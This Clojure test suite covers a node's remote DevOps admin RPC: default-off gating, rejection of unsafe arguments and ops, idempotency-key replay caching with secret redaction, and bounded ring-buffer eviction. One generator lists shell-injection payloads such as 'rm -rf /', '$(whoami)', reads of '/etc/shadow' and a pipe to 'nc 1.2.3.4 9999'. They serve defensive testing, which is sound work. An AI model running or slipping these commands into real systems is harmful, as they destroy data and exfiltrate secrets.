(ns bitecho.bip053-m1-devops-idempotency-and-host-ops-test
  "BIP-053 M1 Strict-TDD Generative & Command-Sequence Replay Suite (Rules 1-6):
   1. Default-off (`:enable-peer-devops-admin? false`) fails closed (`:devops-admin-disabled`)
      with counted `:diagnose`.
   2. Shell-injection args (`; rm -rf`, `$(...)`, `../`, unknown service names, unknown ops,
      extra keys) fail closed (`:devops-arg-invalid` / `:devops-op-not-allowed`).
   3. Mutating `:devops/*` ops without valid `:idempotency-key` / `:req-id` fail closed
      (`:devops-idempotency-key-required`).
   4. Replaying an already-executed `:req-id` or `:idempotency-key` returns the cached
      redacted response and invokes the host executor 1 time total (never 2).
   5. Ring buffer eviction stays strictly bounded (`<= max-entries`) under arbitrary
      command sequences.
   6. End-to-end live E2EE session replay test in `light-node/core` proving 0 duplicate
      host executions and secret redaction on cached replay."
  (:require [bitecho.basalt.core :as basalt]
            [bitecho.crypto :as crypto]
            [bitecho.fressian :as fressian]
            [bitecho.hub.dispatch :as hub-dispatch]
            [bitecho.hub.ops :as hub-ops]
            [bitecho.hub.persistence :as hub-pers]
            [bitecho.light-node.args :as args]
            [bitecho.rpc.registry :as rpc-reg]
            [bitecho.test-env2-helpers :as env2-h]
            [bitecho.transport.peer-rpc :as peer-rpc]
            [clojure.string :as str]
            [clojure.test.check :as tc]
            [clojure.test.check.generators :as gen]
            [clojure.test.check.properties :as prop]
            #?(:clj [clojure.test :refer [deftest is testing]]
               :cljs [cljs.test :refer-macros [deftest is testing]])))

(def ^:private pk-admin "302a300506032b65700321009b33a9ebd1866d6db419edabe2de9ee74c884dc86b4214f60e3a26f04cbd9cfc")
(def ^:private pk-peer2 "302a300506032b6570032100bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb")

(defn- make-node
  [seed-byte epoch]
  (let [seed #?(:clj (byte-array 32 (byte seed-byte))
                :cljs (let [a (js/Uint8Array. 32)] (.fill a seed-byte) a))
        kp (crypto/pure-ed25519-keypair seed)
        pk (basalt/bytes->hex (:public kp))
        sk (:private kp)
        st (assoc (hub-pers/init-light-state {:pubkey-hex pk} {:epoch epoch :economy-enabled? false})
                  :finalized-epoch epoch
                  :epoch epoch)]
    {:state st :pk pk :sk sk}))

(defn- deliver-envelopes
  ([recv-state recv-sk envs]
   (deliver-envelopes recv-state recv-sk envs {:now-ms 1000050}))
  ([recv-state recv-sk envs transport-opts]
   (reduce (fn [{:keys [state net-envelopes stdout-events]} env]
             (let [res (hub-dispatch/handle-wire-payload state (fressian/encode-wire (env2-h/upgrade-env env)) recv-sk transport-opts)]
               {:state (:state res)
                :net-envelopes (into net-envelopes (:net-envelopes res))
                :stdout-events (into stdout-events (:stdout-events res))}))
           {:state recv-state :net-envelopes [] :stdout-events []}
           envs)))

(defn- establish-e2ee-session
  [alice bob]
  (let [r-offer (hub-dispatch/handle-command (:state alice) {"cmd" "offer" "to" (:pk bob) "now_ms" 1000000} (:sk alice))
        a1 (:state r-offer)
        sid (get-in r-offer [:response "session_id"])
        d1 (deliver-envelopes (:state bob) (:sk bob) (:net-envelopes r-offer))
        b1 (:state d1)
        r-acc (hub-dispatch/handle-command b1 {"cmd" "accept" "session_id" sid "now_ms" 1000001} (:sk bob))
        b2 (:state r-acc)
        d2 (deliver-envelopes a1 (:sk alice) (:net-envelopes r-acc))
        a2 (:state d2)]
    {:session-id sid
     :alice (assoc alice :state a2)
     :bob (assoc bob :state b2)}))

;; =============================================================================
;; 1. Default-off (:enable-peer-devops-admin? false) fails closed
;; =============================================================================

(deftest prop-default-off-devops-admin-disabled-test
  (testing "Generative: every :devops/* op fails closed with :devops-admin-disabled + counted :diagnose when disabled"
    (let [op-gen (gen/elements [:devops/service-status
                                :devops/service-restart
                                :devops/portage-dry-run
                                :devops/disk-free
                                :devops/mem-info])
          svc-gen (gen/elements ["bitecho-validator" "bitecho-infra" "bitecho-faucet" "bitecho-indexer"])
          res (tc/quick-check
               50
               (prop/for-all [op op-gen
                              svc svc-gen]
                             (let [payload (if (contains? #{:devops/service-status :devops/service-restart} op)
                                             {:service svc :idempotency-key "idem-1"}
                                             {})
                                   ;; Plan builder default-off
                                   plan-default (peer-rpc/build-structured-devops-plan op payload)
                                   plan-false (peer-rpc/build-structured-devops-plan op payload {:enable-peer-devops-admin? false})
                                   ;; Server reducer default-off even when peer has allowlist grant
                                   st0 (peer-rpc/init-peer-rpc-server-state
                                        {:policy {:enable-peer-devops-admin? false
                                                  :peers {pk-admin {:allow #{op} :sci-tier :devops-admin}}}})
                                   [st1 fx1] (peer-rpc/reduce-peer-rpc-server
                                              st0
                                              {:type :admit-req
                                               :req-id "req-off-1"
                                               :authenticated-sender pk-admin
                                               :op op
                                               :payload payload
                                               :now-ms 1000000
                                               :req-ts-ms 1000000})
                                   diag (some #(when (= :diagnose (:effect %)) %) fx1)
                                   exec (some #(when (= :execute-peer-rpc (:effect %)) %) fx1)]
                               (and (false? (:ok? plan-default))
                                    (= :devops-admin-disabled (:error plan-default))
                                    (false? (:ok? plan-false))
                                    (= :devops-admin-disabled (:error plan-false))
                                    (nil? exec)
                                    (= :devops-admin-disabled (:reason diag))
                                    (= 1 (get-in st1 [:diagnostics :devops-admin-disabled]))
                                    (= :devops-admin-disabled (get-in st1 [:diagnostics :last-error]))))))]
      (is (:pass? res) (pr-str res)))))

;; =============================================================================
;; 2. Shell-injection args, unknown services, unknown ops fail closed
;; =============================================================================

(deftest prop-shell-injection-and-invalid-ops-fail-closed-test
  (testing "Generative: shell-injection args, traversal paths, unknown services, and unknown ops fail closed"
    (let [evil-arg-gen (gen/elements ["; rm -rf /"
                                      "bitecho-infra; rm -rf /"
                                      "$(whoami)"
                                      "`id`"
                                      "../etc/passwd"
                                      "bitecho-infra && cat /etc/shadow"
                                      "bitecho-validator | nc 1.2.3.4 9999"
                                      "sshd"
                                      "nginx"
                                      ""
                                      "   "
                                      "bitecho-infra\nrm -rf /"])
          evil-op-gen (gen/elements [:devops/shell
                                     :devops/exec
                                     :devops/sh
                                     :devops/reboot
                                     :devops/rm-rf
                                     :devops/custom-script])
          res (tc/quick-check
               60
               (prop/for-all [evil-arg evil-arg-gen
                              evil-op evil-op-gen]
                             (let [r-svc-status (peer-rpc/build-structured-devops-plan
                                                 :devops/service-status
                                                 {:service evil-arg}
                                                 {:enable-peer-devops-admin? true})
                                   r-svc-restart (peer-rpc/build-structured-devops-plan
                                                  :devops/service-restart
                                                  {:service evil-arg :idempotency-key "k1"}
                                                  {:enable-peer-devops-admin? true})
                                   r-extra-arg (peer-rpc/build-structured-devops-plan
                                                :devops/disk-free
                                                {:path evil-arg}
                                                {:enable-peer-devops-admin? true})
                                   r-bad-op (peer-rpc/build-structured-devops-plan
                                             evil-op
                                             {:cmd evil-arg}
                                             {:enable-peer-devops-admin? true})]
                               (and (false? (:ok? r-svc-status))
                                    (= :devops-arg-invalid (:error r-svc-status))
                                    (false? (:ok? r-svc-restart))
                                    (= :devops-arg-invalid (:error r-svc-restart))
                                    (false? (:ok? r-extra-arg))
                                    (= :devops-arg-invalid (:error r-extra-arg))
                                    (false? (:ok? r-bad-op))
                                    (= :devops-op-not-allowed (:error r-bad-op))))))]
      (is (:pass? res) (pr-str res))))

  (testing "Allowlisted structured devops plans build exact non-shell argv arrays"
    (let [p-status (peer-rpc/build-structured-devops-plan
                    :devops/service-status {:service "bitecho-validator"} {:enable-peer-devops-admin? true})
          p-restart (peer-rpc/build-structured-devops-plan
                     :devops/service-restart {:service "bitecho-faucet" :idempotency-key "idem-faucet-1"}
                     {:enable-peer-devops-admin? true})
          p-portage (peer-rpc/build-structured-devops-plan
                     :devops/portage-dry-run {} {:enable-peer-devops-admin? true})
          p-df (peer-rpc/build-structured-devops-plan
                :devops/disk-free {} {:enable-peer-devops-admin? true})
          p-free (peer-rpc/build-structured-devops-plan
                  :devops/mem-info {} {:enable-peer-devops-admin? true})
          p-no-idem (peer-rpc/build-structured-devops-plan
                     :devops/service-restart {:service "bitecho-indexer"} {:enable-peer-devops-admin? true})]
      (is (true? (:ok? p-status)))
      (is (false? (:shell p-status)))
      (is (= ["bitecho-validator" "status"] (:argv p-status)))
      (is (true? (:ok? p-restart)))
      (is (true? (:mutating? p-restart)))
      (is (= ["bitecho-faucet" "restart"] (:argv p-restart)))
      (is (true? (:ok? p-portage)))
      (is (= ["emerge" "-upDN" "--getbinpkgonly" "@world"] (:cmd-argv p-portage)))
      (is (true? (:ok? p-df)))
      (is (= ["df" "-h"] (:cmd-argv p-df)))
      (is (true? (:ok? p-free)))
      (is (= ["free" "-m"] (:cmd-argv p-free)))
      (is (false? (:ok? p-no-idem)))
      (is (= :devops-idempotency-key-required (:error p-no-idem))))))

;; =============================================================================
;; 3. Command-Sequence Generative Test: Idempotency Replay & Ring Buffer Bounds
;; =============================================================================

(deftest prop-command-sequence-idempotency-replay-and-ring-buffer-test
  (testing "Generative command-sequence: replaying executed req-id invokes executor 1x, returns cached redacted response, ring buffer stays <= max-entries"
    (let [max-cap 6
          key-pool ["req-1" "req-2" "req-3" "req-4" "req-5" "req-6" "req-7" "req-8" "req-9" "req-10"]
          op-pool [:devops/service-restart :devops/service-status :devops/disk-free :devops/mem-info :devops/portage-dry-run]
          svc-pool ["bitecho-validator" "bitecho-infra" "bitecho-faucet" "bitecho-indexer"]
          cmd-gen (gen/hash-map
                   :req-id (gen/elements key-pool)
                   :op (gen/elements op-pool)
                   :svc (gen/elements svc-pool)
                   :peer (gen/elements [pk-admin pk-peer2]))
          res (tc/quick-check
               50
               (prop/for-all [cmds (gen/vector cmd-gen 5 35)]
                             (let [init-st (peer-rpc/init-peer-rpc-server-state
                                            {:max-devops-idempotency max-cap
                                             :policy {:enable-peer-devops-admin? true
                                                      :peers {pk-admin {:allow (set op-pool)
                                                                        :sci-tier :devops-admin
                                                                        :rate-limit {:max-per-min 600}}
                                                              pk-peer2 {:allow (set op-pool)
                                                                        :sci-tier :devops-admin
                                                                        :rate-limit {:max-per-min 600}}}}})
                                   sim (reduce
                                        (fn [{:keys [st exec-counts cached-by-key ok? t]} {:keys [req-id op svc peer]}]
                                          (if-not ok?
                                            {:st st :exec-counts exec-counts :cached-by-key cached-by-key :ok? false :t t}
                                            (let [payload (if (contains? #{:devops/service-status :devops/service-restart} op)
                                                            {:service svc :idempotency-key req-id}
                                                            {:idempotency-key req-id})
                                                  k [peer op req-id]
                                                  in-ring? (contains? (:devops-admin-idempotency st) k)
                                                  ring-full? (>= (count (:devops-admin-idempotency st)) max-cap)
                                                  [st1 fx1] (peer-rpc/reduce-peer-rpc-server
                                                             st
                                                             {:type :admit-req
                                                              :req-id req-id
                                                              :authenticated-sender peer
                                                              :op op
                                                              :payload payload
                                                              :now-ms t
                                                              :req-ts-ms t})
                                                  exec-fx (some #(when (= :execute-peer-rpc (:effect %)) %) fx1)
                                                  cached-fx (some #(when (= :return-cached-devops-response (:effect %)) %) fx1)
                                                  diag-fx (some #(when (= :diagnose (:effect %)) %) fx1)
                                                  bounded? (and (<= (count (:devops-admin-idempotency st1)) max-cap)
                                                                (<= (count (:devops-admin-idempotency-order st1)) max-cap))]
                                              (cond
                                                in-ring?
                                                ;; Must hit cache iff payload matches, else fail closed :rpc-idempotency-payload-mismatch!
                                                (let [expected-same? (= (rpc-reg/canonical-payload-sha256 payload)
                                                                        (get-in st [:devops-admin-idempotency k :payload-sha256]))
                                                      step-ok? (and bounded?
                                                                    (nil? exec-fx)
                                                                    (if expected-same?
                                                                      (and (some? cached-fx)
                                                                           (true? (:duplicate? cached-fx))
                                                                           (= :devops-admin-idempotency-replay (:reason diag-fx))
                                                                           (= (get cached-by-key k) (:cached-response cached-fx)))
                                                                      (and (nil? cached-fx)
                                                                           (= :rpc-idempotency-payload-mismatch (:reason diag-fx)))))]
                                                  {:st st1
                                                   :exec-counts exec-counts
                                                   :cached-by-key cached-by-key
                                                   :ok? step-ok?
                                                   :t (+ t 10)})

                                                ring-full?
                                                ;; BIP-059 S4a-2 (Axiom 2847 M1): saturated durable DevOps ring fails closed :devops-idempotency-ring-full!
                                                (let [step-ok? (and bounded?
                                                                    (nil? exec-fx)
                                                                    (nil? cached-fx)
                                                                    (= :devops-idempotency-ring-full (:reason diag-fx)))]
                                                  {:st st1
                                                   :exec-counts exec-counts
                                                   :cached-by-key cached-by-key
                                                   :ok? step-ok?
                                                   :t (+ t 10)})

                                                :else
                                                ;; Fresh execution: executes once and records redacted response
                                                (let [raw-resp {:ok? true
                                                                :op op
                                                                :output (str "executed " req-id " token=SUPERSECRET999")
                                                                :privkey "deadbeef"}
                                                      [st2 _] (peer-rpc/reduce-peer-rpc-server
                                                               st1
                                                               {:type :record-devops-response
                                                                :sender peer
                                                                :op op
                                                                :req-id req-id
                                                                :idempotency-key req-id
                                                                :response raw-resp
                                                                :now-ms (+ t 5)})
                                                      stored (get-in st2 [:devops-admin-idempotency k :response])
                                                      redacted-ok? (and (map? stored)
                                                                        (not (contains? stored :privkey))
                                                                        (not (str/includes? (str (:output stored)) "SUPERSECRET999")))
                                                      bounded2? (and (<= (count (:devops-admin-idempotency st2)) max-cap)
                                                                     (<= (count (:devops-admin-idempotency-order st2)) max-cap))
                                                      step-ok? (and bounded? bounded2? (some? exec-fx) (nil? cached-fx) redacted-ok?)]
                                                  {:st st2
                                                   :exec-counts (update exec-counts k (fnil inc 0))
                                                   :cached-by-key (assoc cached-by-key k stored)
                                                   :ok? step-ok?
                                                   :t (+ t 10)})))))
                                        {:st init-st :exec-counts {} :cached-by-key {} :ok? true :t 1000000}
                                        cmds)]
                               (:ok? sim))))]
      (is (:pass? res) (pr-str res)))))

;; =============================================================================
;; 4. Live E2EE Session Replay Test (0 Duplicate Host Executions)
;; =============================================================================

(deftest live-e2ee-devops-replay-executes-once-test
  (testing "Live E2EE session: replaying :devops/service-restart with same req-id returns cached redacted response with 1 host execution total"
    (let [alice0 (make-node 51 200)
          bob0 (make-node 52 200)
          {:keys [session-id alice bob]} (establish-e2ee-session alice0 bob0)
          ;; Enable --enable-peer-devops-admin on bob and grant alice :devops/service-restart
          bob-enabled (hub-ops/enable-peer-devops-admin-policy (:state bob))
          b-grant (hub-dispatch/handle-command bob-enabled
                                               {"cmd" "rpc-policy"
                                                "peer" (:pk alice)
                                                "allow" "devops/service-restart,devops/disk-free"
                                                "tier" "devops-admin"
                                                "now_ms" 1000010}
                                               (:sk bob))
          exec-count (atom 0)
          run-host-exec! (fn [bob-st exec-evt]
                           (swap! exec-count inc)
                           (hub-dispatch/handle-command
                            bob-st
                            {"cmd" "rpc-respond"
                             "session_id" (get exec-evt "session_id")
                             "req_id" (get exec-evt "req_id")
                             "op" (get exec-evt "op")
                             "ok" true
                             "result" {:status "restarted"
                                       :service "bitecho-validator"
                                       :output "rc-service ok passphrase=TOPSECRET123"}
                             "now_ms" 1000025}
                            (:sk bob)))
          ;; 1st request: fresh execution
          r1 (hub-dispatch/handle-command (:state alice)
                                          {"cmd" "rpc"
                                           "session_id" session-id
                                           "op" "devops/service-restart"
                                           "payload" "{:service \"bitecho-validator\" :idempotency-key \"idem-restart-42\"}"
                                           "req_id" "req-devops-42"
                                           "now_ms" 1000020}
                                          (:sk alice))
          b1 (deliver-envelopes (:state b-grant) (:sk bob) (:net-envelopes r1))
          exec-evt1 (some #(when (= "peer-rpc-exec-request" (get % "event")) %) (:stdout-events b1))
          _ (is (some? exec-evt1) "Fresh devops op must emit peer-rpc-exec-request")
          _ (is (= "devops/service-restart" (get exec-evt1 "op")))
          b1-resp (run-host-exec! (:state b1) exec-evt1)
          a1 (deliver-envelopes (:state r1) (:sk alice) (:net-envelopes b1-resp))
          res-evt1 (some #(when (= "peer-rpc-response" (get % "event")) %) (:stdout-events a1))
          _ (is (= 1 @exec-count))
          _ (is (true? (get res-evt1 "ok")))
          _ (is (= "restarted" (get-in res-evt1 ["result" :status])))
          _ (is (not (str/includes? (str (get-in res-evt1 ["result" :output])) "TOPSECRET123")))

          ;; 2nd request (LIVE REPLAY with same req-id): MUST return cached redacted response & 0 host executions!
          r2 (hub-dispatch/handle-command (:state a1)
                                          {"cmd" "rpc"
                                           "session_id" session-id
                                           "op" "devops/service-restart"
                                           "payload" "{:service \"bitecho-validator\" :idempotency-key \"idem-restart-42\"}"
                                           "req_id" "req-devops-42"
                                           "now_ms" 1000030}
                                          (:sk alice))
          b2 (deliver-envelopes (:state b1-resp) (:sk bob) (:net-envelopes r2))
          exec-evt2 (some #(when (= "peer-rpc-exec-request" (get % "event")) %) (:stdout-events b2))
          cached-evt2 (some #(when (= "peer-rpc-devops-cached-replay" (get % "event")) %) (:stdout-events b2))
          a2 (deliver-envelopes (:state r2) (:sk alice) (:net-envelopes b2))
          res-evt2 (some #(when (= "peer-rpc-response" (get % "event")) %) (:stdout-events a2))]
      (is (nil? exec-evt2) "Replay must NOT emit peer-rpc-exec-request")
      (is (some? cached-evt2) "Replay must emit peer-rpc-devops-cached-replay diagnostic event")
      (is (= 1 @exec-count) "Host executor must be invoked 1 time total, never 2")
      (is (true? (get res-evt2 "ok")))
      (is (= "restarted" (get-in res-evt2 ["result" :status])))
      (is (not (str/includes? (str (get-in res-evt2 ["result" :output])) "TOPSECRET123")))))

  (testing "check-and-record-devops-idempotency enforces required key, cached replay, and bounded ring eviction"
    (let [st0 (peer-rpc/init-peer-rpc-server-state {:max-devops-idempotency 3})
          [st-miss r-miss] (peer-rpc/check-and-record-devops-idempotency st0 "   " :devops/service-restart 1000 {:peer pk-admin})
          _ (is (false? (:ok? r-miss)))
          _ (is (false? (:duplicate? r-miss)))
          _ (is (= :devops-idempotency-key-required (:error r-miss)))
          _ (is (= 1 (get-in st-miss [:diagnostics :devops-idempotency-key-required])))
          [st1 r1] (peer-rpc/check-and-record-devops-idempotency st0 "k1" :devops/service-restart 1001 {:peer pk-admin})
          _ (is (true? (:ok? r1)))
          _ (is (false? (:duplicate? r1)))
          _ (is (= st1 (:state r1)))
          [st1r _] (peer-rpc/record-devops-idempotency-response
                    st1 "k1" :devops/service-restart {:ok? true :output "done secret=LEAKME"} 1002 {:peer pk-admin})
          [_ r1-dup] (peer-rpc/check-and-record-devops-idempotency st1r "k1" :devops/service-restart 1003 {:peer pk-admin})
          _ (is (false? (:ok? r1-dup)))
          _ (is (true? (:duplicate? r1-dup)))
          _ (is (= true (get-in r1-dup [:cached-response :ok?])))
          _ (is (not (str/includes? (str (get-in r1-dup [:cached-response :output])) "LEAKME")))
          ;; Fill past max-devops-idempotency = 3 -> BIP-059 S4a-2 (Axiom 2847 M1): fails closed :devops-idempotency-ring-full, k1 stays pinned!
          [st2 _] (peer-rpc/check-and-record-devops-idempotency st1r "k2" :devops/service-restart 1004 {:peer pk-admin})
          [st3 _] (peer-rpc/check-and-record-devops-idempotency st2 "k3" :devops/service-restart 1005 {:peer pk-admin})
          [st4 r4] (peer-rpc/check-and-record-devops-idempotency st3 "k4" :devops/service-restart 1006 {:peer pk-admin})]
      (is (= 3 (count (:devops-admin-idempotency st4))))
      (is (= 3 (count (:devops-admin-idempotency-order st4))))
      (is (false? (:ok? r4)))
      (is (= :devops-idempotency-ring-full (:error r4)))
      (is (contains? (:devops-admin-idempotency st4)
                     (peer-rpc/devops-idempotency-cache-key pk-admin :devops/service-restart "k1")))))

  (testing "CLI args/parse-light-node-args parses --enable-peer-devops-admin (default false)"
    (let [p-default (args/parse-light-node-args ["serve"] {})
          p-enabled (args/parse-light-node-args ["serve" "--enable-peer-devops-admin"] {})]
      (is (not (:enable-peer-devops-admin? p-default)))
      (is (true? (:enable-peer-devops-admin? p-enabled))))))
